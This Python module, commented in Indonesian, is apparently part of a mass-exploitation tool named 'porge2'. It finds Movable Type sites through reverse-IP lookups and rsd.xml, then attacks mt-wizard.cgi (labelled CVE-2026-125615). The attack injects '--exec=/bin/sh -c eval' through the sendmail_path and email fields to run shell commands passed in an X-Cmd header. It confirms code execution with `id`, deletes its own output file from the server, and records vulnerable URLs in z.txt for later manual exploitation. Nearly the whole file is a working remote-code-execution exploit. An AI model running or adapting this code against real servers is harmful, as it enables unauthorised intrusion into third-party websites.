# mt_wizard_check.py - Mode EKSEKUSI mt-wizard.cgi (CVE-2026-125615) untuk porge2
#
# Alur PENCARIAN TARGET sama persis dengan mode MT biasa:
#   IP -> reverse IP (proxy hackertarget) -> domain -> /rsd.xml
#      -> <apiLink> (menunjuk mt-xmlrpc.cgi) -> ...
#
# Yang BEDA hanya eksekusinya:
#   1. path apiLink di-switch:  mt-xmlrpc.cgi  ->  mt-wizard.cgi
#      (direktori sama, karena rsd.xml menunjukkan path MT yang sebenarnya)
#   2. GET mt-wizard.cgi wajib 200, selain itu SKIP total (tidak diproses)
#   3. Cek vuln cukup satu perintah: `id`
#      -> output HARUS mengandung uid= / gid= / groups=
#         kalau tidak ada  =>  TIDAK vuln (tidak disimpan)
#   4. Vuln => tulis path mt-wizard.cgi ke z.txt, format sama seperti mv.txt
#      ("URL|status") supaya bisa dieksekusi manual terpisah.
#
# Teknik eksekusi diambil apa adanya dari fix2.py: POST form wizard
# (__mode=run_step, sendmail_path=/usr/bin/prove, email_address_main
# berisi trik --exec) + perintah shell di header X-Cmd, output ditulis
# ke mt-static/support/poc-*.txt lalu dibaca kembali dan di-rm (self-clean).

import os
import re
import secrets
import ssl
import threading
import urllib.error
import urllib.parse
import urllib.request
from urllib.parse import urlparse

from cache_manager import get_watchdog

# ---- konstanta exploit (identik fix2.py) ----
PROGRAM = "/usr/bin/prove"
FROM_ARGUMENT = '--exec=/bin/sh -c eval${IFS}"$HTTP_X_CMD"'
COMMAND_HEADER = "X-Cmd"
SUPPORT_DIR = "mt-static/support"
CHECK_CMD = "id"
TIMEOUT = 20          # detik per HTTP request (wizard + readback)

Z_FILE = "z.txt"      # relatif ke CWD, sama seperti mv.txt / mv4.txt

# sinyal sukses `id`: "uid=0(root) gid=0(root) groups=0(root)"
VULN_RE = re.compile(r"uid=\d+\(|gid=\d+\(|groups=\d+")

_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
_write_lock = threading.Lock()
_seen = set()          # dedup z.txt dalam satu run


# ────────────────────────────── z.txt ──────────────────────────────
def _ensure_z_file():
    if not os.path.exists(Z_FILE):
        open(Z_FILE, "a").close()


def _preload_seen():
    """Muat isi z.txt supaya tidak dobel walau proses di-restart."""
    if not os.path.exists(Z_FILE):
        return
    try:
        with open(Z_FILE, "r") as f:
            for line in f:
                line = line.strip()
                if line:
                    _seen.add(line.split("|")[0])
    except Exception:
        pass


def save_z(url_wizard, status_code=200):
    """Tulis URL mt-wizard.cgi ke z.txt (format sama seperti mv.txt)."""
    with _write_lock:
        if url_wizard in _seen:
            return False
        _ensure_z_file()
        with open(Z_FILE, "a") as f:
            f.write(f"{url_wizard}|{status_code}\n")
        _seen.add(url_wizard)
    return True


# ─────────────────────────── HTTP helper ───────────────────────────
def _ssl_ctx():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def _target(url, connect_ip=None):
    """Bangun (url_final, host_hdr) — kalau connect_ip ada, tulis ke URL
    literal dan pakai hostname asli di header Host (trik scanner)."""
    if not connect_ip:
        return url, None
    p = urlparse(url)
    netloc = f"{connect_ip}:{p.port}" if p.port else connect_ip
    return urllib.parse.urlunsplit((p.scheme, netloc, p.path, p.query, "")), p.netloc


def _http(method, url, data=None, extra_headers=None, connect_ip=None, timeout=TIMEOUT):
    """Return (status, body). status None = error koneksi."""
    final_url, host_hdr = _target(url, connect_ip)
    headers = {"User-Agent": _UA}
    if host_hdr:
        headers["Host"] = host_hdr
    if extra_headers:
        headers.update(extra_headers)
    req = urllib.request.Request(final_url, data=data, headers=headers, method=method)
    ctx = _ssl_ctx()
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = ""
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            pass
        return e.code, body
    except Exception:
        return None, ""


def trigger(url_wizard, shell_command, connect_ip=None, timeout=TIMEOUT):
    """POST form wizard + header X-Cmd (teknik fix2.py)."""
    form = urllib.parse.urlencode({
        "__mode": "run_step",
        "step": "optional",
        "next_step": "optional",
        "mail_transfer": "sendmail",
        "sendmail_path": PROGRAM,
        "email_address_main": FROM_ARGUMENT,
        "test_mail_address": "postmaster@example.test",
        "test": "1",
    })
    return _http("POST", url_wizard, data=form.encode("utf-8"),
                 extra_headers={"Content-Type": "application/x-www-form-urlencoded",
                                COMMAND_HEADER: shell_command},
                 connect_ip=connect_ip, timeout=timeout)


# ───────────────────────────── probe ──────────────────────────────
def wizard_probe(url_wizard, connect_ip=None, verbose=True):
    """
    Satu URL mt-wizard.cgi, satu putaran:
      GET  wizard        -> wajib 200, kalau bukan: SKIP (False)
      POST `id` + readback -> cek uid=/gid=/groups=
      POST `rm -f`        -> bersihkan file di target
    Return True hanya kalau benar-benar vuln (output `id` valid).
    """
    w = get_watchdog()
    w.tick(f"wizard:start:{url_wizard}")

    # 1) fingerprint: wajib 200
    st, _ = _http("GET", url_wizard, connect_ip=connect_ip)
    if st != 200:
        w.tick(f"wizard:skip:{url_wizard}:{st}")
        if verbose:
            print(f"[-] wizard {url_wizard} -> {st or 'ERR'} (skip, bukan 200)", flush=True)
        return False

    # 2) trigger `id` dengan readback ke file
    name = "poc-%s.txt" % secrets.token_hex(8)
    base = url_wizard.rsplit("/", 1)[0]
    path_on_target = f"{SUPPORT_DIR}/{name}"
    trigger(url_wizard, f"( {CHECK_CMD} ) > {path_on_target} 2>&1", connect_ip=connect_ip)
    w.tick(f"wizard:posted:{url_wizard}")

    # 3) readback
    read_url = f"{base}/{path_on_target}"
    st2, out = _http("GET", read_url, connect_ip=connect_ip)

    # 4) selalu bersihkan (self-clean), sukses/gagal readback
    trigger(url_wizard, "rm -f %s" % path_on_target, connect_ip=connect_ip)

    if st2 != 200 or not (out or "").strip():
        w.tick(f"wizard:no_readback:{url_wizard}:{st2}")
        return False

    if not VULN_RE.search(out):
        if verbose:
            snippet = " ".join(out.split())[:120]
            print(f"[-] wizard {url_wizard} tidak vuln (output `id` tanpa "
                  f"uid/gid/groups): {snippet!r}", flush=True)
        w.tick(f"wizard:clean:{url_wizard}")
        return False

    w.tick(f"wizard:VULN:{url_wizard}")
    return True


def preload():
    _preload_seen()


def wizard_url_from_apilink(api_url):
    """Tukar nama CGI pada apiLink hasil rsd.xml:
       .../mt-xmlrpc.cgi  ->  .../mt-wizard.cgi   (direktori sama)
    Kalau apiLink bukan mt-xmlrpc.cgi, tambahkan mt-wizard.cgi di path-nya."""
    p = urlparse(api_url)
    path = p.path or "/"
    if path.endswith("/mt-xmlrpc.cgi"):
        path = path[: -len("mt-xmlrpc.cgi")] + "mt-wizard.cgi"
    elif path.endswith("/mt-wizard.cgi"):
        pass
    else:
        path = path.rstrip("/") + "/mt-wizard.cgi"
    return urllib.parse.urlunsplit((p.scheme, p.netloc, path, "", ""))
